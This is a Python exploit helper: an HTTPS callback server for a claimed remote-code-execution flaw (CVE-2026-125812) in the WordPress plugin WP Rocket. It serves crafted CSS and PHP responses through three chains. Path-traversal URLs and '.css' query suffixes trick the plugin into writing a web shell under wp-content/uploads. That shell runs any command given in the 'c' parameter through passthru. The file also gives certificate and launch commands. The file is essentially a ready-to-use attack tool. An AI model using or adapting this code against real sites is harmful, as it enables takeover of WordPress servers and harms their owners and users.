#!/usr/bin/env python3
"""CVE-2026-125812 — callback server for WP Rocket < 3.24.2 RCE.

Serves the three chains of CVE-2026-125812:

for certificate, invoke the command:
openssl req -x509 -newkey rsa:2048 -nodes -days 365 \
-keyout key.pem -out cert.pem \
-subj "/CN=172.17.0.1" \
-addext "subjectAltName=IP:172.17.0.1" \
-addext "basicConstraints=critical,CA:FALSE" \
-addext "keyUsage=critical,digitalSignature,keyEncipherment" \
-addext "extendedKeyUsage=serverAuth"

Run (HTTPS required if the target's WP Rocket rejects private/plaintext hosts):
    python3 callback2.py --listen 0.0.0.0:443 \
        --public-url https://host.docker.internal \
        --cert cert.pem --key key.pem
"""

import argparse
import sys
import ssl
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

MARKER = "RS_OK_WPR_RCE_233\r\n"

# PHP that is written to disk and then executed. Sink 1 writes this as-is;
# Sinks 2 and 3 embed it in the CSS body (outside the background block) so it
# also ends up on disk and executes.
SHELL_PHP = (
    f'<?php echo "{MARKER}";'
    ' if(isset($_GET["c"])){passthru($_GET["c"]);}'
    ' echo "\\n"; ?>'
)


class Handler(BaseHTTPRequestHandler):
    server_version = "wpr-cb/1.0"

    def _send(self, body, content_type):
        if isinstance(body, str):
            body = body.encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        path, _, query = self.path.partition("?")
        pub = self.server.public_url
        print(f"[listener] GET {self.path}", file=sys.stderr)

        # Sink 1: beacon font CSS. The url() path is the traversal + shell path.
        if path.rstrip("/").endswith("/font"):
            body = (
                "@font-face{src:url("
                f"{pub}/../../../../../../wp-content/uploads/shell.php);}}"
            )
            self._send(body, "text/css")
            return

        # Sink 3: CSS payload fetched through the preconnect URL.
        if self._is_sink3_css(path, query):
            body = f".wpr{{background:url({pub}/px.png);}}\n" + SHELL_PHP
            self._send(body, "text/css")
            return

        # Sink 2: CSS payload for lazyload_css_bg_img. The fetch URL carries a
        # query suffix ending in .css so the remote fetch branch is taken while
        # the stored path (parsed from PHP_URL_PATH) keeps the .php target.
        # Checked BEFORE the shell handler because both may collapse to the same
        # .php path; the query distinguishes them.
        if self._is_sink2_css(path, query):
            body = f".wpr{{background:url({pub}/px.png);}}\n" + SHELL_PHP
            self._send(body, "text/css")
            return

        # Sink 1: fetch of the shell body that gets written to shell.php
        # (no query on this fetch).
        if path.rstrip("/").endswith("/shell.php"):
            self._send(SHELL_PHP, "application/octet-stream")
            return

        self.send_error(404)

    @staticmethod
    def _is_sink3_css(path, query):
        # Original preconnect URL: {cb}/../../../../../wp-content/uploads/shell3.php?rel=stylesheet
        # After HTTP-client path collapse: /wp-content/uploads/shell3.php?rel=stylesheet
        return path.rstrip("/").endswith("/shell3.php") and "rel=stylesheet" in query

    @staticmethod
    def _is_sink2_css(path, query):
        # Original href: {cb}/a/../../../../../../wp-content/uploads/shell2.php?x=b.css
        # After client-side path collapse we receive: /wp-content/uploads/shell2.php?x=b.css
        if not path.endswith(".php"):
            return False
        if not query:
            return False
        # Accept any query whose value (or bare token) ends in .css
        for part in query.split("&"):
            if part.endswith(".css"):
                return True
            if "=" in part and part.split("=", 1)[1].endswith(".css"):
                return True
        return False

    def log_message(self, *_):
        pass


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--listen", default="127.0.0.1:9443", help="host:port to bind")
    parser.add_argument("--public-url", help="HTTPS URL the target uses to reach this listener")
    parser.add_argument("--cert", required=True, help="TLS certificate PEM")
    parser.add_argument("--key", required=True, help="TLS private key PEM")
    args = parser.parse_args()

    host, port = args.listen.rsplit(":", 1)
    public_url = (args.public_url or f"https://{args.listen}").rstrip("/")

    server = ThreadingHTTPServer((host, int(port)), Handler)
    server.public_url = public_url

    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context.load_cert_chain(args.cert, args.key)
    server.socket = context.wrap_socket(server.socket, server_side=True)

    print(f"[*] Callback listener on {public_url} (Ctrl-C to stop)", file=sys.stderr)
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        pass
    finally:
        server.server_close()


if __name__ == "__main__":
    main()
